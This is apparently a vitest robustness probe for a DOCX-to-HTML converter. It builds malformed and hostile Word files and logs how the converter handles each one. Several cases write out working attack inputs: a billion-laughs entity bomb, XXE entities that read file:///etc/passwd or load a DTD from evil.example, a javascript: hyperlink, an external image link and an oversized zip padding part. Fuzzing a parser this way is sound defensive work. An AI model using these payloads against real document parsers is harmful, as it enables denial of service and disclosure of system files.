import { describe, it } from 'vitest';
import { appendFileSync } from 'node:fs';
import JSZip from 'jszip';
import { convertDocx } from '../lib/docxConvert';
import { openDocx } from '../lib/docx';
import { attempt } from './hostile';

const out = (line: string) => appendFileSync(process.env.PROBE_OUT ?? '/tmp/probe.out', line + '\n');
const W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"';
const para = (t: string) => `<w:p><w:r><w:t>${t}</w:t></w:r></w:p>`;
const doc = (body: string) => `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document ${W}><w:body>${body}</w:body></w:document>`;

async function docxBytes(body: string | Uint8Array, extra: Record<string, string | Uint8Array> = {}, opts: { contentTypes?: string } = {}) {
  const zip = new JSZip();
  zip.file('[Content_Types].xml', opts.contentTypes ?? '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Default Extension="png" ContentType="image/png"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>');
  zip.file('_rels/.rels', '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>');
  zip.file('word/document.xml', typeof body === 'string' ? body : body, { compression: 'DEFLATE' });
  for (const [n, d] of Object.entries(extra)) zip.file(n, d, { compression: 'DEFLATE' });
  const bytes = await zip.generateAsync({ type: 'uint8array', compression: 'DEFLATE' });
  return bytes.buffer.slice(bytes.byteOffset, bytes.byteOffset + bytes.byteLength) as ArrayBuffer;
}
const convertAndOpen = async (buf: ArrayBuffer) => {
  const book = await openDocx(buf, 'Fallback', { convert: async (b) => convertDocx(b) });
  const html: string[] = [];
  for (let i = 0; i < Math.min(book.chapterCount, 2); i++) html.push(await book.loadChapter(i));
  return `${book.chapterCount} chapters; ${html.join('').length} chars`;
};
const rss = () => Math.round(process.memoryUsage().rss / 1048576);

describe('probe: DOCX', () => {
  it('runs', async () => {
    const png = Uint8Array.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52, 0, 0, 0, 1, 0, 0, 0, 1, 8, 2, 0, 0, 0, 0x90, 0x77, 0x53, 0xde]);
    const cases: Array<[string, () => Promise<unknown>]> = [
      ['empty file', async () => convertAndOpen(new ArrayBuffer(0))],
      ['PDF bytes renamed .docx', async () => convertAndOpen(new TextEncoder().encode('%PDF-1.7\n1 0 obj<<>>endobj').buffer as ArrayBuffer)],
      ['EPUB renamed .docx', async () => { const z = new JSZip(); z.file('mimetype', 'application/epub+zip'); z.file('META-INF/container.xml', '<x/>'); const b = await z.generateAsync({ type: 'uint8array' }); return convertAndOpen(b.buffer.slice(b.byteOffset, b.byteOffset + b.byteLength) as ArrayBuffer); }],
      ['password-protected (OLE container)', async () => convertAndOpen(Uint8Array.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1, 0, 0, 0, 0, 0, 0, 0, 0]).buffer as ArrayBuffer)],
      ['truncated docx', async () => { const b = new Uint8Array(await docxBytes(doc(para('x')))); return convertAndOpen(b.slice(0, b.length >> 1).buffer as ArrayBuffer); }],
      ['malformed document.xml', async () => convertAndOpen(await docxBytes('<w:document><w:body><w:p><w:r><w:t>unclosed'))],
      ['document.xml not XML', async () => convertAndOpen(await docxBytes('\u0000\u0001 garbage'))],
      ['empty body', async () => convertAndOpen(await docxBytes(doc('')))],
      ['billion laughs', async () => { const lol = '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;"><!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;"><!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;"><!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;"><!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;"><!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;"><!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">]>'; return convertAndOpen(await docxBytes(`${lol}<w:document ${W}><w:body><w:p><w:r><w:t>&lol9;</w:t></w:r></w:p></w:body></w:document>`)); }],
      ['external entity file:///etc/passwd', async () => convertAndOpen(await docxBytes(`<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/passwd">]><w:document ${W}><w:body><w:p><w:r><w:t>&x;</w:t></w:r></w:p></w:body></w:document>`))],
      ['external entity http', async () => convertAndOpen(await docxBytes(`<?xml version="1.0"?><!DOCTYPE d [<!ENTITY % x SYSTEM "http://evil.example/x.dtd">%x;]><w:document ${W}><w:body>${para('a')}</w:body></w:document>`))],
      ['hyperlink javascript: and external image relationship', async () => convertAndOpen(await docxBytes(doc(`<w:p><w:hyperlink r:id="rId9"><w:r><w:t>click</w:t></w:r></w:hyperlink></w:p><w:p><w:r><w:drawing><wp:inline xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><a:graphic><a:graphicData><pic:pic xmlns:pic="http://schemas.openxmlformats.org/drawingml/2006/picture"><pic:blipFill><a:blip r:link="rId8"/></pic:blipFill></pic:pic></a:graphicData></a:graphic></wp:inline></w:drawing></w:r></w:p>`), { 'word/_rels/document.xml.rels': '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="javascript:alert(1)" TargetMode="External"/><Relationship Id="rId8" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="http://evil.example/x.png" TargetMode="External"/></Relationships>' }))],
      ['.docm with macros and OLE embedding', async () => convertAndOpen(await docxBytes(doc(para('macro doc')), { 'word/vbaProject.bin': new Uint8Array(2000), 'word/embeddings/oleObject1.bin': new Uint8Array(5000) }, { contentTypes: '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>' }))],
      ['EMF and WMF images', async () => convertAndOpen(await docxBytes(doc(`<w:p><w:r><w:pict><v:shape xmlns:v="urn:schemas-microsoft-com:vml" xmlns:o="urn:schemas-microsoft-com:office:office"><v:imagedata r:id="rId5"/></v:shape></w:pict></w:r></w:p>${para('after')}`), { 'word/media/image1.emf': new Uint8Array(500), 'word/_rels/document.xml.rels': '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId5" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/image1.emf"/></Relationships>' }))],
      ['image: 1x1 png declares 60000x60000', async () => convertAndOpen(await docxBytes(doc(para('x')), { 'word/media/image1.png': (() => { const p = new Uint8Array(png); new DataView(p.buffer).setUint32(16, 60000); new DataView(p.buffer).setUint32(20, 60000); return p; })() }))],
      ['100,000-row table', async () => { const rows = Array.from({ length: 100000 }, (_, i) => `<w:tr><w:tc><w:p><w:r><w:t>${i}</w:t></w:r></w:p></w:tc><w:tc><w:p><w:r><w:t>cell</w:t></w:r></w:p></w:tc></w:tr>`).join(''); return convertAndOpen(await docxBytes(doc(`<w:tbl>${rows}</w:tbl>`))); }],
      ['nested tables 500 levels', async () => { const open = '<w:tbl><w:tr><w:tc>'; const close = '<w:p/></w:tc></w:tr></w:tbl>'; return convertAndOpen(await docxBytes(doc(open.repeat(500) + para('deep') + close.repeat(500)))); }],
      ['2,000-level list nesting', async () => convertAndOpen(await docxBytes(doc(Array.from({ length: 2000 }, (_, i) => `<w:p><w:pPr><w:numPr><w:ilvl w:val="${i % 9}"/><w:numId w:val="1"/></w:numPr></w:pPr><w:r><w:t>i${i}</w:t></w:r></w:p>`).join(''))))],
      ['document.xml 120 MB (valid paragraphs)', async () => { const chunk = para('x'.repeat(1000)); const body = chunk.repeat(120_000); const before = rss(); const r = await convertAndOpen(await docxBytes(doc(body))); return `${r}; rss ${before} -> ${rss()} MB`; }],
      ['zip bomb: document.xml 400 MB of spaces (declared in the zip, tiny file)', async () => { const before = rss(); const bytes = new Uint8Array(400 * 1024 * 1024).fill(32); const buf = await docxBytes(`<?xml version="1.0"?><w:document ${W}><w:body>` as unknown as string, { 'word/pad.xml': bytes }); const r = await convertAndOpen(buf); return `${r}; file ${buf.byteLength} bytes; rss ${before} -> ${rss()} MB`; }],
      ['one 40 MB image', async () => { const big = new Uint8Array(40 * 1024 * 1024); big.set(png); return convertAndOpen(await docxBytes(doc(`<w:p><w:r><w:drawing><wp:inline xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><a:graphic><a:graphicData><pic:pic xmlns:pic="http://schemas.openxmlformats.org/drawingml/2006/picture"><pic:blipFill><a:blip r:embed="rId5"/></pic:blipFill></pic:pic></a:graphicData></a:graphic></wp:inline></w:drawing></w:r></w:p>`), { 'word/media/image1.png': big, 'word/_rels/document.xml.rels': '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId5" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/image1.png"/></Relationships>' })); }],
    ];
    const only = process.env.PROBE_CASE;
    if (only === undefined) {
      out(`PROBECOUNT ${cases.length}`);
      cases.forEach(([n], i) => out(`PROBENAME ${i} ${n}`));
      return;
    }
    for (const [name, run] of cases.filter((_, i) => String(i) === only)) {
      const r = await attempt(name, run, 80000);
      out(`PROBE docx | ${name} | ${r.outcome} ${r.ms}ms ${r.message ?? ''} ${r.outcome === 'ok' ? String(JSON.stringify(r.result ?? '')).slice(0, 120) : ''}`);
    }
  }, 900000);
});
